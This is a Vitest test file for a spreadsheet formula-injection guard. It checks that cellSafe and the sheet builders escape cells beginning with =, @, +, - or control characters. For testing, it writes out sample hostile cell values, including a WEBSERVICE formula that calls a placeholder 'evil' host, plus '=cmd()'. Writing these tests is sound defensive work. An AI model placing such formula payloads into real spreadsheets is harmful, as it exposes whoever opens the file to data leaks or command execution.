/// <reference types="vitest/globals" />
/**
 * AF-5 — Spreadsheet formula-injection guard (client-side xlsx export).
 *
 * Groups:
 *   A — cellSafe escapes formula-leading characters, leaves benign strings
 *   B — aoaToSheetSafe / jsonToSheetSafe sanitise string cells, pass non-strings
 */

import { describe, it, expect } from 'vitest';
import * as XLSX from 'xlsx';
import { cellSafe, aoaToSheetSafe, jsonToSheetSafe } from '@/lib/xlsx-safe';

// ─── A: cellSafe ──────────────────────────────────────────────────────────────

describe('A — cellSafe', () => {
  it('A1: escapes a leading "=" (formula)', () => {
    expect(cellSafe('=cmd()')).toBe("'=cmd()");
  });

  it('A2: escapes a leading "@"', () => {
    expect(cellSafe('@x')).toBe("'@x");
  });

  it('A3: escapes a leading "+"', () => {
    expect(cellSafe('+1')).toBe("'+1");
  });

  it('A4: escapes a leading "-"', () => {
    expect(cellSafe('-1')).toBe("'-1");
  });

  it('A5: escapes a leading tab and carriage return', () => {
    expect(cellSafe('\tx')).toBe("'\tx");
    expect(cellSafe('\rx')).toBe("'\rx");
  });

  it('A6: leaves benign strings untouched', () => {
    expect(cellSafe('Verma Traders')).toBe('Verma Traders');
    expect(cellSafe('OUT-2026-001')).toBe('OUT-2026-001');
    expect(cellSafe('')).toBe('');
  });

  it('A7: is idempotent — an already-escaped value is not double-escaped', () => {
    expect(cellSafe(cellSafe('=evil'))).toBe("'=evil");
  });
});

// ─── B: sheet builders ──────────────────────────────────────────────────────

describe('B — aoaToSheetSafe / jsonToSheetSafe', () => {
  it('B1: aoaToSheetSafe escapes a formula-leading string cell', () => {
    const ws = aoaToSheetSafe([['=WEBSERVICE("http://evil")', 42]]);
    const rows = XLSX.utils.sheet_to_json<string[]>(ws, { header: 1 });
    expect(rows[0][0]).toBe("'=WEBSERVICE(\"http://evil\")");
    // non-string cells pass through unchanged
    expect(rows[0][1]).toBe(42);
  });

  it('B2: jsonToSheetSafe escapes a formula-leading value', () => {
    const ws = jsonToSheetSafe([{ Name: '@SUM(A1)', Amount: 100 }]);
    const rows = XLSX.utils.sheet_to_json<Record<string, unknown>>(ws);
    expect(rows[0].Name).toBe("'@SUM(A1)");
    expect(rows[0].Amount).toBe(100);
  });
});
